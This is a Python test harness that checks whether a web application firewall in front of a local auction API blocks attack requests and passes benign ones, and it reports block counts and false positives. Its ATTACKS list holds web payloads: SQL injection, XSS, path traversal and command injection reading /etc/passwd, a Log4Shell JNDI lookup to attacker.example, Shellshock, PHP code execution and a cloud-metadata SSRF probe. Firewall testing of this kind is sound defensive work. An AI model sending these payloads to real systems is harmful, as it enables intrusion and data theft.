"""B9: WAF effectiveness - attack payloads (should be blocked with 403) and benign requests
(must NOT be blocked). Each request is sent to the WAF and, for comparison, to the gateway
without WAF. Run against a LOCAL stack only.

usage: python3 -I waf_payloads.py [waf_url=http://localhost:8001] [gateway_url=http://localhost:8000] [setup_url=http://localhost:8888]
"""
import http.client
import json
import random
import string
import sys
import urllib.parse

WAF = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8001"
GW = sys.argv[2] if len(sys.argv) > 2 else "http://localhost:8000"
SETUP = sys.argv[3] if len(sys.argv) > 3 else "http://localhost:8888"


def send(base, method, path, body=None, headers=None):
    u = urllib.parse.urlsplit(base)
    conn = http.client.HTTPConnection(u.hostname, u.port, timeout=15)
    h = {"Content-Type": "application/json", "User-Agent": "kronyka-waf-test"}
    h.update(headers or {})
    data = body if isinstance(body, (bytes, type(None))) else json.dumps(body).encode()
    conn.request(method, path, body=data, headers=h)  # path is sent as-is (no normalisation)
    r = conn.getresponse()
    out = r.status, r.read().decode(errors="replace")
    conn.close()
    return out


def token():
    name = "waf" + "".join(random.choices(string.ascii_lowercase, k=8))
    send(SETUP, "POST", "/api/auth/register", {"username": name, "password": "Passw0rd!", "full_name": "Waf Tester"})
    s, b = send(SETUP, "POST", "/api/auth/login", {"username": name, "password": "Passw0rd!"})
    return name, json.loads(b)["result"]["access_token"]


user, tok = token()
_, seller_tok = token()
auth = {"Authorization": f"Bearer {tok}"}
s, b = send(SETUP, "POST", "/api/auctions/dutch", {
    "title": "Đồng hồ Casio - 2024 (mới 99%)", "start_price": 1000, "floor_price": 10, "step_decrement": 1,
    "step_interval_seconds": 60, "start_time": "2020-01-01T00:00:00Z", "end_time": "2099-01-01T00:00:00Z"},
    headers={"Authorization": f"Bearer {seller_tok}"})
dutch_id = json.loads(b)["result"]["auction_id"]
s, b = send(SETUP, "POST", "/api/auctions/dutch", {
    "title": "To be cancelled", "start_price": 1000, "floor_price": 10, "step_decrement": 1,
    "step_interval_seconds": 60, "start_time": "2020-01-01T00:00:00Z", "end_time": "2099-01-01T00:00:00Z"},
    headers={"Authorization": f"Bearer {seller_tok}"})
cancel_id = json.loads(b)["result"]["auction_id"]
seller_auth = {"Authorization": f"Bearer {seller_tok}"}


def waf_blocked(status, body):
    """A WAF block is a 403 that does not come from the API (the API always answers JSON)."""
    return status == 403 and not body.lstrip().startswith("{")


def stopped_before_app(status, body):
    """Blocked by the WAF, or rejected by the edge nginx itself (malformed path, method)."""
    return waf_blocked(status, body) or (status in (400, 405) and not body.lstrip().startswith("{"))

ATTACKS = [
    ("SQLi in query", "GET", "/api/auctions?type=VICKREY'%20OR%20'1'='1", None, {}),
    ("SQLi UNION in query", "GET", "/api/auctions?status=1%20UNION%20SELECT%20password_hash%20FROM%20users--", None, {}),
    ("SQLi in JSON body", "POST", "/api/auth/login", {"username": "admin' OR 1=1--", "password": "x"}, {}),
    ("XSS in JSON body", "POST", "/api/auth/register", {"username": "xss" + user, "password": "Passw0rd!", "full_name": "<script>alert(document.cookie)</script>"}, {}),
    ("XSS in query", "GET", "/api/auctions?q=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E", None, {}),
    ("Path traversal (raw path)", "GET", "/api/auctions/../../../../etc/passwd", None, {}),
    ("Path traversal in query", "GET", "/api/auctions?file=../../../../etc/passwd", None, {}),
    ("Command injection in body", "POST", "/api/auth/login", {"username": "a;cat /etc/passwd", "password": "x"}, {}),
    ("Log4Shell JNDI in header", "GET", "/api/auctions", None, {"User-Agent": "${jndi:ldap://attacker.example/a}"}),
    ("Shellshock in header", "GET", "/api/auctions", None, {"User-Agent": "() { :; }; /bin/bash -c 'id'"}),
    ("Scanner user agent", "GET", "/api/auctions", None, {"User-Agent": "sqlmap/1.7.2#stable (https://sqlmap.org)"}),
    ("PHP injection in query", "GET", "/api/auctions?x=%3C%3Fphp%20system('id')%3B%20%3F%3E", None, {}),
    ("SSRF metadata URL", "GET", "/api/auctions?url=http://169.254.169.254/latest/meta-data/", None, {}),
    ("Spring4Shell class loader", "GET", "/api/auctions?class.module.classLoader.resources.context.parent.pipeline.first.pattern=x", None, {}),
    ("Restricted extension", "GET", "/api/auctions/.env", None, {}),
    ("Method not allowed (TRACE)", "TRACE", "/api/auctions", None, {}),
]

BENIGN = [
    ("List auctions", "GET", "/api/auctions?page=0&size=20", None, {}),
    ("List with filters", "GET", "/api/auctions?type=DUTCH&status=ACTIVE&size=5", None, {}),
    ("Auction detail", "GET", f"/api/auctions/{dutch_id}", None, {}),
    ("Dutch price", "GET", f"/api/auctions/{dutch_id}/price", None, {}),
    ("Login", "POST", "/api/auth/login", {"username": user, "password": "Passw0rd!"}, {}),
    ("Register (Vietnamese name)", "POST", "/api/auth/register", {"username": "ok" + user, "password": "Mật-khẩu_2024!", "full_name": "Nguyễn Văn A (Đội 4)"}, {}),
    ("Me", "GET", "/api/auth/me", None, auth),
    ("Create Vickrey (unicode title)", "POST", "/api/auctions", {"title": "Bộ sưu tập tem 1975 - hàng hiếm & đẹp", "reserve_price": 100,
        "start_time": "2099-01-01T00:00:00Z", "commit_end_time": "2099-01-02T00:00:00Z", "reveal_end_time": "2099-01-03T00:00:00Z"}, auth),
    ("Buy Dutch with max_price", "POST", f"/api/auctions/{dutch_id}/buy-dutch?max_price=5000", None, auth),
    ("Cancel own auction (DELETE)", "DELETE", f"/api/auctions/{cancel_id}", None, seller_auth),
]

print(f"{'request':38} {'gateway':>8} {'WAF':>6}  verdict")
blocked = stopped = false_pos = 0
for name, m, p, b, h in ATTACKS:
    g, _ = send(GW, m, p, b, h)
    w, body = send(WAF, m, p, b, h)
    blocked += waf_blocked(w, body)
    stopped += stopped_before_app(w, body)
    verdict = "BLOCKED (WAF)" if waf_blocked(w, body) else "stopped at edge nginx" if stopped_before_app(w, body) else "reached app"
    print(f"{name:38} {g:>8} {w:>6}  {verdict}")
print()
for name, m, p, b, h in BENIGN:
    w, body = send(WAF, m, p, b, h)
    fp = waf_blocked(w, body)
    false_pos += fp
    print(f"{name:38} {'':>8} {w:>6}  {'FALSE POSITIVE' if fp else 'ok'}")
print(f"\nAttacks blocked by the WAF rules: {blocked}/{len(ATTACKS)}; stopped before the app: {stopped}/{len(ATTACKS)}; "
      f"false positives on benign traffic: {false_pos}/{len(BENIGN)}")
